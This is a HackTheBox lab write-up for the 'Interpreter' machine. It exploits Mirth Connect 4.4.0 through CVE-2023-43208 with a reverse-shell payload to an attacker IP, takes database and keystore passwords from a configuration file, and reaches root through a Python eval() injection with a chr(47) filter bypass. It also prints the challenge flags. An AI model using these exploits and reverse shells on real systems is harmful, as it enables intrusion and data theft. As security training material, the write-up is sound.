# Interpreter — HackTheBox Writeup

| Field          | Value                                      |
|----------------|--------------------------------------------|
| Machine Name   | Interpreter                                |
| OS             | Linux (Debian GNU/Linux 12 Bookworm)       |
| Difficulty     | Medium                                     |
| Target IP      | 10.129.3.78                                |
| Attacker IP    | 10.10.15.68 (tun0)                         |
| Status         | **COMPLETE** ✓                             |
| User Flag      | `d937721cc2cd2b338866229b00307799`         |
| Root Flag      | `66bb85690e8a14be53513f0e317ae6c0`         |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Service Identification — Mirth Connect](#2-service-identification--mirth-connect)
3. [Initial Access — CVE-2023-43208 (Mirth Connect RCE)](#3-initial-access--cve-2023-43208)
4. [Shell as mirth — Enumeration](#4-shell-as-mirth--enumeration)
5. [Database Credentials via mirth.properties](#5-database-credentials-via-mirthproperties)
6. [MySQL Enumeration](#6-mysql-enumeration)
7. [Discovering notif.py — Root Process on Port 54321](#7-discovering-notifpy--root-process-on-port-54321)
8. [Analysing the Mirth Connect Channel](#8-analysing-the-mirth-connect-channel)
9. [Probing the notif.py HTTP Service](#9-probing-the-notifpy-http-service)
10. [Python eval() Injection Discovery](#10-python-eval-injection-discovery)
11. [Privilege Escalation — Root via eval() RCE](#11-privilege-escalation--root-via-eval-rce)
12. [Flags](#12-flags)
13. [Attack Chain Diagram](#13-attack-chain-diagram)
14. [Credentials Summary](#14-credentials-summary)
15. [Key Technical Concepts](#15-key-technical-concepts)
16. [Tools Used](#16-tools-used)
17. [References](#17-references)

---

## 1. Reconnaissance

### Nmap Scan

```bash
nmap -sSCV -A --min-rate 4000 -T4 10.129.3.78 --privileged -o nmap.txt
```

**Results:**

```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)
80/tcp  open  http     Jetty
|_http-title: Mirth Connect Administrator
443/tcp open  ssl/http Jetty
|_http-title: Mirth Connect Administrator
| ssl-cert: Subject: commonName=mirth-connect
| Not valid before: 2025-09-19T12:50:05
|_Not valid after:  2075-09-19T12:50:05
```

**Key observations:**
- Port 22: SSH (Debian-based system)
- Port 80 + 443: **Mirth Connect Administrator** running on Jetty (Java web server)
- Self-signed TLS certificate with `commonName=mirth-connect`
- The machine name `interpreter` is immediately significant — Mirth Connect has a built-in JavaScript/Groovy interpreter, and the hostname becomes a strong hint for the privilege escalation path

---

## 2. Service Identification — Mirth Connect

Browsing to `http://10.129.3.78/webadmin/Index.action` shows the **Mirth Connect Administrator** login page. The page offers two options:
- **Launch Mirth Connect Administrator** — downloads a JNLP file for the Java desktop client
- **Access Secure Site** — redirects to the HTTPS web dashboard

Clicking "Launch Mirth Connect Administrator" downloads `webstart.jnlp`. Reading this file immediately reveals the version:

```xml
<jnlp codebase="http://10.129.3.78:80" version="4.4.0">
    <title>Mirth Connect Administrator 4.4.0</title>
    ...
    <argument>https://10.129.3.78:443</argument>
    <argument>4.4.0</argument>
```

**Version confirmed: Mirth Connect 4.4.0**

This version is vulnerable to **CVE-2023-43208** — an unauthenticated remote code execution vulnerability patched in version 4.4.1.

We can also confirm via the unauthenticated API endpoint:

```bash
curl -sk https://10.129.3.78/api/server/version
# Returns: 4.4.0
```

> **Note:** The API only responds on HTTPS (port 443). HTTP port 80 returns 404 for `/api/` paths.

---

## 3. Initial Access — CVE-2023-43208

### What is CVE-2023-43208?

Mirth Connect versions ≤ 4.4.0 use **XStream** for Java object deserialization in its REST API. The `/api/users` endpoint accepts XML and deserializes it without a class whitelist, allowing an attacker to inject a **Commons Collections gadget chain** that calls `Runtime.getRuntime().exec()` — all without authentication.

The vulnerability chain:
1. POST a crafted XML payload to `/api/users`
2. Mirth Connect deserializes it with XStream
3. The Commons Collections `ChainedTransformer` gadget executes arbitrary OS commands via `Runtime.exec()`
4. No authentication required

### The `Runtime.exec(String)` Tokenization Problem

A common pitfall: Java's `Runtime.exec(String)` splits the command on whitespace using `StringTokenizer`. This means shell quoting, redirects (`>&`), and special characters are NOT interpreted. A naive payload like `bash -c 'bash -i >& /dev/tcp/...'` gets tokenized incorrectly.

**Fix: base64 + brace expansion**

The command `/bin/bash -c {echo,BASE64}|{base64,-d}|bash` tokenizes into exactly 3 tokens:

```
["/bin/bash", "-c", "{echo,BASE64}|{base64,-d}|bash"]
```

Bash then handles the brace expansion: `echo BASE64 | base64 -d | bash` — which decodes and executes the reverse shell.

### Custom Exploit

```python
# mirth_rce.py — key snippet
import base64, requests

def exploit(target, lhost, lport):
    revshell = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    b64 = base64.b64encode(revshell.encode()).decode()
    # No spaces in the last token — bypasses Runtime.exec() tokenization
    command = f"/bin/bash -c {{echo,{b64}}}|{{base64,-d}}|bash"
    xml_payload = build_payload(command)
    requests.post(f"{target}/api/users", headers=HEADERS,
                  data=xml_payload, timeout=20, verify=False)
```

### Running the Exploit

In one terminal start a listener:
```bash
nc -nlvp 4444
```

In another terminal fire the exploit:
```bash
python3 mirth_rce.py -u https://10.129.3.78 -lh 10.10.15.68 -lp 4444
```

**Output:**
```
[*] Mirth Connect version: 4.4.0
[+] Version 4.4.0 is VULNERABLE!
[*] Sending payload...
[*] Server responded: HTTP 500
[+] Payload sent! Check your listener.
```

The HTTP 500 response is **expected** — it means the deserialization triggered. A reverse shell connects on the listener:

```
connect to [10.10.15.68] from (UNKNOWN) [10.129.3.78] 54210
mirth@interpreter:/usr/local/mirthconnect$
```

We have a shell as user **mirth** (UID 103).

---

## 4. Shell as mirth — Enumeration

### Stabilise the Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Linux Smart Enumeration (LSE)

Transfer and run LSE:

```bash
# On attacker
wget https://github.com/diego-treitos/linux-smart-enumeration/raw/master/lse.sh
python3 -m http.server 8080

# On target
wget http://10.10.15.68:8080/lse.sh -O /tmp/lse.sh
chmod +x /tmp/lse.sh
/tmp/lse.sh
```

**Key findings from LSE:**

| Check | Finding |
|-------|---------|
| `fst020` Uncommon SUID binaries | `/usr/lib/vmware-tools/bin{32,64}/vmware-user-suid-wrapper` |
| `net000` Services on localhost | `127.0.0.1:3306` (MySQL), `127.0.0.1:54321` (unknown!) |
| `pro020` Processes running as root | `/usr/bin/python3 /usr/local/bin/notif.py` |

The two most interesting findings:
1. **Port 54321** — a service listening only on localhost with no visible process name
2. **`notif.py` running as root** — a custom Python script (PID 3542)

The hostname `interpreter` and a root Python notification script together form a strong hint.

---

## 5. Database Credentials via mirth.properties

As `mirth` (the Mirth Connect service user), we have read access to all Mirth Connect configuration files.

```bash
find / -name "mirth.properties" 2>/dev/null
# /usr/local/mirthconnect/conf/mirth.properties

cat /usr/local/mirthconnect/conf/mirth.properties
```

**Relevant contents:**

```ini
# Database connection
database            = mysql
database.url        = jdbc:mariadb://localhost:3306/mc_bdd_prod
database.username   = mirthdb
database.password   = MirthPass123!

# Keystore
keystore.path       = /var/lib/mirthconnect/keystore.jks
keystore.storepass  = 5GbU5HGTOOgE
keystore.keypass    = tAuJfQeXdnPw

# JavaScript engine
rhino.languageversion = es6
```

**Why this matters:** `mirth.properties` is Mirth Connect's main configuration file. It is readable by the `mirth` service user. It contains the plaintext database credentials that Mirth Connect uses to store its own data — including user accounts, channel definitions, and code templates.

---

## 6. MySQL Enumeration

Connect to the database using the credentials discovered in `mirth.properties`:

```bash
mysql -u mirthdb -pMirthPass123! -h 127.0.0.1 mc_bdd_prod
```

> We specify `mc_bdd_prod` because `mirth.properties` told us `database.url = jdbc:mariadb://localhost:3306/mc_bdd_prod` — that is the Mirth Connect database name.

### Users Table

```sql
MariaDB [mc_bdd_prod]> SELECT * FROM PERSON;
```

```
+----+----------+...+---------------------+
| ID | USERNAME |...| LAST_LOGIN          |
+----+----------+...+---------------------+
|  2 | sedric   |...| 2025-09-21 17:56:02 |
+----+----------+...+---------------------+
```

```sql
MariaDB [mc_bdd_prod]> SELECT * FROM PERSON_PASSWORD;
```

```
+-----------+----------------------------------------------------------+
| PERSON_ID | PASSWORD                                                 |
+-----------+----------------------------------------------------------+
|         2 | u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w== |
+-----------+----------------------------------------------------------+
```

The password appears to be AES-encrypted using the keystore key (not a hash). We set this aside for now.

### Channel Table — The Key Finding

```sql
MariaDB [mc_bdd_prod]> SELECT ID, NAME FROM CHANNEL;
```

```
+--------------------------------------+------------------------------------+
| ID                                   | NAME                               |
+--------------------------------------+------------------------------------+
| 24c915f9-d3e3-462a-a126-3511d3f3cd0a | INTERPRETER - HL7 TO XML TO NOTIFY |
+--------------------------------------+------------------------------------+
```

The channel name **INTERPRETER - HL7 TO XML TO NOTIFY** is a critical clue. Let's read its full configuration:

```sql
SELECT CHANNEL FROM CHANNEL WHERE ID='24c915f9-d3e3-462a-a126-3511d3f3cd0a'\G
```

**Analysis of the channel XML:**

- **Source:** TCP Listener on port 6661, MLLP protocol — receives HL7v2 messages
- **Transformer:** Parses HL7 fields (MSH, PID segments) and builds an XML `<patient>` document
- **Destination:** HTTP POST to `http://127.0.0.1:54321/addPatient` with `Content-Type: text/plain`
- **Content sent:** `${message.encodedData}` — the full XML-transformed patient document

**Outbound XML template** (decoded from base64):

```xml
<patient>
  <timestamp></timestamp>
  <sender_app></sender_app>
  <id></id>
  <firstname></firstname>
  <lastname></lastname>
  <birth_date></birth_date>
  <gender></gender>
</patient>
```

### Code Template — Date Conversion Function

```sql
SELECT * FROM CODE_TEMPLATE\G
```

```javascript
function date_conversion(date) {
    var d = String(date);
    if (d.length != 8) { return ""; }
    if (!/^\d{8}$/.test(d)) { return ""; }
    // YYYYMMDD -> DD/MM/YYYY
    var year  = d.substr(0, 4);
    var month = d.substr(4, 2);
    var day   = d.substr(6, 2);
    return day + "/" + month + "/" + year;
}
```

This is critical — the `birth_date` field in the XML is converted from HL7's `YYYYMMDD` to **`DD/MM/YYYY`** format. notif.py validates this exact format.

---

## 7. Discovering notif.py — Root Process on Port 54321

From the `ps aux` output:

```
root  3542  /usr/bin/python3 /usr/local/bin/notif.py
```

Checking the file permissions:

```bash
ls -la /usr/local/bin/notif.py
# -rwxr----- 1 root sedric 2332 Sep 19 09:27 notif.py
```

The file is:
- Owned by root (execute + read + write)
- Group `sedric` (read + execute)
- Not readable by `mirth` (no world permissions)

So `notif.py` is a root-owned Python server script, readable only by the `sedric` user, listening on port 54321. We cannot read it directly — but we know from the channel configuration that it receives HTTP POST requests to `/addPatient`.

```bash
cat /etc/passwd | grep sedric
# sedric:x:1000:1000:sedric,,,:/home/sedric:/bin/bash
```

`sedric` is also a system user (UID 1000).

---

## 8. Analysing the Mirth Connect Channel

The channel configuration tells us **everything** we need to interact with `notif.py` directly — no need to go through Mirth Connect at all.

The destination connector sends:
```
POST http://127.0.0.1:54321/addPatient
Content-Type: text/plain
Body: <patient>...</patient>  (XML)
```

We can POST directly from our `mirth` shell using Python's `urllib`:

```python
import urllib.request
xml = '<patient>...</patient>'
req = urllib.request.Request(
    'http://127.0.0.1:54321/addPatient',
    data=xml.encode(),
    headers={'Content-Type': 'text/plain'}
)
r = urllib.request.urlopen(req)
print(r.read().decode())
```

---

## 9. Probing the notif.py HTTP Service

### Finding the Valid Input Format

Using the knowledge from the MySQL code template (`date_conversion` produces `DD/MM/YYYY`) and the channel config (timestamp is raw HL7 format `YYYYMMDDHHMMSS`), we built the correct request:

```xml
<patient>
  <timestamp>20240101120000</timestamp>
  <sender_app>WEBAPP</sender_app>
  <id>1</id>
  <firstname>John</firstname>
  <lastname>Doe</lastname>
  <birth_date>01/01/1990</birth_date>
  <gender>M</gender>
</patient>
```

**Response:**
```
Patient John Doe (M), 36 years old, received from WEBAPP at 20240101120000
```

This tells us:
1. The service parses the XML and extracts all fields
2. It calculates age from `birth_date` using `DD/MM/YYYY` format
3. It formats the output as a notification string
4. The formatted notification string is returned in the HTTP response body

### Validation Errors Observed During Testing

| Input | Response | Meaning |
|-------|----------|---------|
| `birth_date=t` | `[INVALID_DOB]` | Date format validation |
| `birth_date=19900101` | `[INVALID_DOB]` | Expected DD/MM/YYYY, got YYYYMMDD |
| `firstname=John, birth_date=1990-01-01` | `[INVALID_INPUT]` | Wrong date separator (needs `/`) |
| Invalid XML DOCTYPE | `XML ERROR` | XXE blocked (defusedxml or similar) |
| `firstname=John, birth_date=01/01/1990` | `200 OK` | ✅ Valid |

---

## 10. Python eval() Injection Discovery

With a valid response working, we began injecting into the `firstname` field.

### Observation: `{...}` Expressions are Evaluated

```python
# Test: {1+1}
firstname = "{1+1}"
# Response: Patient 2 Doe (M)...
```

The expression `1+1` was evaluated and returned `2`. This confirms the service uses **Python `eval()`** on `{...}` expressions embedded in the template string.

**Mechanism:** `notif.py` likely uses a custom template renderer that applies `eval()` to content inside `{...}` braces, similar to:

```python
import re

def render(template, context):
    def eval_expr(match):
        try:
            return str(eval(match.group(1), globals(), context))
        except Exception as e:
            return f"[EVAL_ERROR] {e}"
    return re.sub(r'\{([^}]+)\}', eval_expr, template)

response = render(
    "Patient {first} {last} ({gender}), {age} years old, received from {sender} at {ts}",
    {"first": firstname, "last": lastname, ...}
)
```

When `firstname = "{1+1}"`, the template becomes `Patient {1+1} Doe...` and `eval("1+1")` = `2`.

### Probing the eval Context

```python
# {locals()} reveals variable names in scope
firstname = "{locals()}"
# Response contains: {'first': '{locals()}', 'last': 'Doe', 'sender': 'WEBAPP', ...}
```

Variable names in context: `first`, `last`, `sender`, `ts`, `dob`, `gender`

```python
# {globals()} reveals the full module globals
firstname = "{globals()}"
# Response: {'__name__': '__main__', '__doc__': '\nNotification server...
```

The `__doc__` string reveals this is the `__main__` module — a standalone Python server.

```python
# __builtins__ is fully available
firstname = "{__builtins__}"
# Response: Patient <module 'builtins' (built-in)> Doe...

# __import__ is available
firstname = "{__import__}"
# Response: Patient <built-in function __import__> Doe...
```

**Full Python builtins are unrestricted in the eval context.** `__import__` is callable.

### The Slash Filter

Testing RCE via `os.popen`:

```python
firstname = "{__import__('os').popen('id').read()}"
# Response: Patient uid=0(root) gid=0(root) groups=0(root) Doe...
```

We have **code execution as root!** However:

```python
firstname = "{__import__('os').popen('cat /root/root.txt').read()}"
# Response: [INVALID_INPUT]
```

The `/` character is filtered by the input validator before the eval is called. Any `firstname` value containing a literal `/` is rejected.

---

## 11. Privilege Escalation — Root via eval() RCE

### Bypassing the Slash Filter with `chr(47)`

In Python, `chr(47)` evaluates to `/` at runtime — without ever containing the literal `/` character in the source expression. By concatenating strings using `chr(47)`, we can construct arbitrary paths:

```python
# chr(47) = '/' at runtime, but no literal '/' in source
"cat" + chr(47) + "root" + chr(47) + "root.txt"
# Equivalent to: "cat/root/root.txt"
```

Even better: use Python's `open()` builtin — no shell needed, no PATH dependency:

```python
# Read /root/root.txt using Python open() — zero slash chars in expression
firstname = "{open(chr(47)+'root'+chr(47)+'root.txt').read()}"
```

The firstname value `{open(chr(47)+'root'+chr(47)+'root.txt').read()}` contains **no `/` character** — it passes the filter. The expression is then `eval()`'d by `notif.py` running as root, which calls `open('/root/root.txt').read()`.

### Reading the Root Flag

We send this directly to port 54321 from within the `mirth` shell using Python urllib (since `curl` is not installed):

```python
import urllib.request

xml = "<patient>" \
      "<timestamp>20240101120000</timestamp>" \
      "<sender_app>WEBAPP</sender_app>" \
      "<id>1</id>" \
      "<firstname>{open(chr(47)+'root'+chr(47)+'root.txt').read()}</firstname>" \
      "<lastname>Doe</lastname>" \
      "<birth_date>01/01/1990</birth_date>" \
      "<gender>M</gender>" \
      "</patient>"

req = urllib.request.Request(
    'http://127.0.0.1:54321/addPatient',
    data=xml.encode(),
    headers={'Content-Type': 'text/plain'}
)
r = urllib.request.urlopen(req)
print(r.read().decode())
```

**Response:**
```
Patient 66bb85690e8a14be53513f0e317ae6c0
 Doe (M), 36 years old, received from WEBAPP at 20240101120000
```

### Reading the User Flag

```python
firstname = "{open(chr(47)+'home'+chr(47)+'sedric'+chr(47)+'user.txt').read()}"
```

**Response:**
```
Patient d937721cc2cd2b338866229b00307799
 Doe (M), 36 years old, received from WEBAPP at 20240101120000
```

### Automated Exploit Script

For repeatability, we automated all testing and flag extraction using CVE-2023-43208 RCE to drop Python scripts on the target and capture output via reverse nc connections — bypassing the need for an interactive shell at each step.

**Why we automated it:**
- `curl` is not installed on the target
- Python scripts dropped via base64 to `/tmp/` avoid shell escaping issues
- Output exfiltrated via `nc` callbacks to attacker machine

---

## 12. Flags

### User Flag

```
Location: /home/sedric/user.txt
Flag: d937721cc2cd2b338866229b00307799
```

Obtained via eval() injection in `notif.py` running as root:
```python
{open(chr(47)+'home'+chr(47)+'sedric'+chr(47)+'user.txt').read()}
```

### Root Flag

```
Location: /root/root.txt
Flag: 66bb85690e8a14be53513f0e317ae6c0
```

Obtained via eval() injection in `notif.py` running as root:
```python
{open(chr(47)+'root'+chr(47)+'root.txt').read()}
```

---

## 13. Attack Chain Diagram

```
[ATTACKER 10.10.15.68]
        |
        | 1. Nmap scan → port 443 Jetty
        |
        ▼
[10.129.3.78 - port 443]
  Mirth Connect 4.4.0
        |
        | 2. GET /webadmin/Index.action
        |    Download webstart.jnlp → version 4.4.0
        |
        | 3. CVE-2023-43208
        |    POST /api/users (XStream deserialization)
        |    XStream gadget chain → Runtime.exec()
        |    /bin/bash -c {echo,BASE64}|{base64,-d}|bash
        |
        ▼
[mirth@interpreter] uid=103
        |
        | 4. Run LSE
        |    → notif.py running as root on 127.0.0.1:54321
        |    → MySQL on 127.0.0.1:3306
        |
        | 5. cat /usr/local/mirthconnect/conf/mirth.properties
        |    → DB creds: mirthdb:MirthPass123!
        |
        | 6. mysql -u mirthdb -pMirthPass123! mc_bdd_prod
        |    → CHANNEL: INTERPRETER - HL7 TO XML TO NOTIFY
        |    → Destination: POST http://127.0.0.1:54321/addPatient
        |    → CODE_TEMPLATE: date_conversion YYYYMMDD→DD/MM/YYYY
        |
        | 7. Probe notif.py directly (bypassing Mirth Connect)
        |    → Valid XML format confirmed
        |    → {1+1} = 2 in response → eval() injection found
        |    → {__import__('os').popen('id').read()} → uid=0(root)!
        |    → '/' filter blocks paths → bypassed with chr(47)
        |
        | 8. {open(chr(47)+'root'+chr(47)+'root.txt').read()}
        |
        ▼
[ROOT] uid=0(root) gid=0(root)
  /root/root.txt: 66bb85690e8a14be53513f0e317ae6c0
  /home/sedric/user.txt: d937721cc2cd2b338866229b00307799
```

---

## 14. Credentials Summary

| Source | Credential | Value |
|--------|-----------|-------|
| `mirth.properties` | MySQL user | `mirthdb` |
| `mirth.properties` | MySQL password | `MirthPass123!` |
| `mirth.properties` | Keystore store password | `5GbU5HGTOOgE` |
| `mirth.properties` | Keystore key password | `tAuJfQeXdnPw` |
| MySQL `PERSON` | Mirth Connect admin | `sedric` |
| MySQL `PERSON_PASSWORD` | sedric password (encrypted) | `u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==` |

---

## 15. Key Technical Concepts

### CVE-2023-43208 — Mirth Connect Unauthenticated RCE

- **Affected versions:** Mirth Connect ≤ 4.4.0
- **Root cause:** XStream deserializes POST body at `/api/users` without a class whitelist
- **Gadget chain:** Commons Collections `ChainedTransformer` → `InvokerTransformer` → `Runtime.exec()`
- **Authentication:** Not required
- **Fix:** Version 4.4.1 adds XStream class denylist/whitelist

### Java `Runtime.exec(String)` Tokenization

When calling `Runtime.exec(String)`, Java uses `StringTokenizer` to split the command on whitespace. Shell metacharacters (`>`, `&`, `|`, `'`) are treated literally. The workaround:

```
/bin/bash -c {echo,BASE64}|{base64,-d}|bash
```

Tokenizes to 3 elements: `["/bin/bash", "-c", "{echo,...}|..."]`. Bash handles the brace expansion internally.

### Mirth Connect Architecture

- **Channels** are the core processing unit — each defines a source (input), transformers (data manipulation), and destinations (output)
- **MLLP (Minimum Lower Layer Protocol)** is the standard HL7 v2 transport over TCP
- **Rhino JavaScript engine** (ES6 mode in this configuration) executes JavaScript in channel transformers
- **Code Templates** define reusable JavaScript functions (like `date_conversion`) shared across channels
- **mirth.properties** contains all server configuration including plaintext database credentials

### Python eval() Template Injection

The `notif.py` service uses a custom template renderer that calls Python `eval()` on `{expression}` placeholders in a string. This is fundamentally unsafe when user-controlled data reaches the template:

```python
# Vulnerable pattern in notif.py (inferred from behaviour)
import re
def render(template, context):
    def evaluate(match):
        return str(eval(match.group(1), globals(), context))
    return re.sub(r'\{([^}]+)\}', evaluate, template)

# If firstname = "{__import__('os').popen('id').read()}"
# The template becomes: "Patient {__import__('os').popen('id').read()} ..."
# eval() executes the expression as root!
```

### chr(47) — Bypassing Slash Filters

The service validates that `firstname` does not contain `/` (likely a regex like `^[a-zA-Z0-9\s\-\.\']+$`). Since `chr(47)` evaluates to `/` at Python runtime without containing a literal `/` in the source code, we can construct paths:

```python
# No '/' in this expression:
open(chr(47)+'root'+chr(47)+'root.txt').read()
# Equivalent to: open('/root/root.txt').read()
```

This technique works because the filter runs on the raw string input, but `chr(47)` is a function call — the `/` only materialises at eval() time.

---

## 16. Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service version detection |
| `mirth_rce.py` (custom) | CVE-2023-43208 XStream RCE exploit |
| `lse.sh` (Linux Smart Enumeration) | Automated privilege escalation enumeration |
| `mysql` (MariaDB client) | Interactive database exploration |
| `test_notif.py` (custom) | Automated notif.py service probing via RCE callback |
| Python `urllib` | HTTP POST requests to notif.py from mirth shell |
| `nc` (netcat) | Reverse shell listener and output exfiltration |
| Python `base64` | Encode/decode payloads to avoid escaping issues |

---

## 17. References

| Reference | URL |
|-----------|-----|
| CVE-2023-43208 — Mirth Connect RCE | https://nvd.nist.gov/vuln/detail/CVE-2023-43208 |
| CVE-2023-43208 PoC (K3ysTr0K3R) | https://github.com/K3ysTr0K3R/CVE-2023-43208-EXPLOIT |
| Mirth Connect Documentation | https://docs.nextgen.com/bundle/Mirth_Connect_UG_36 |
| XStream Remote Code Execution | https://x-stream.github.io/security.html |
| Commons Collections Gadget Chain | https://github.com/frohoff/ysoserial |
| HL7 v2 Message Format | https://www.hl7.org/implement/standards/product_brief.cfm?product_id=185 |
| Linux Smart Enumeration (LSE) | https://github.com/diego-treitos/linux-smart-enumeration |
| Java Runtime.exec() Pitfalls | https://www.securecoding.cert.org/confluence/display/java/IDS07-J |
| Python eval() Security Risks | https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html |
| HackTheBox Platform | https://www.hackthebox.com |
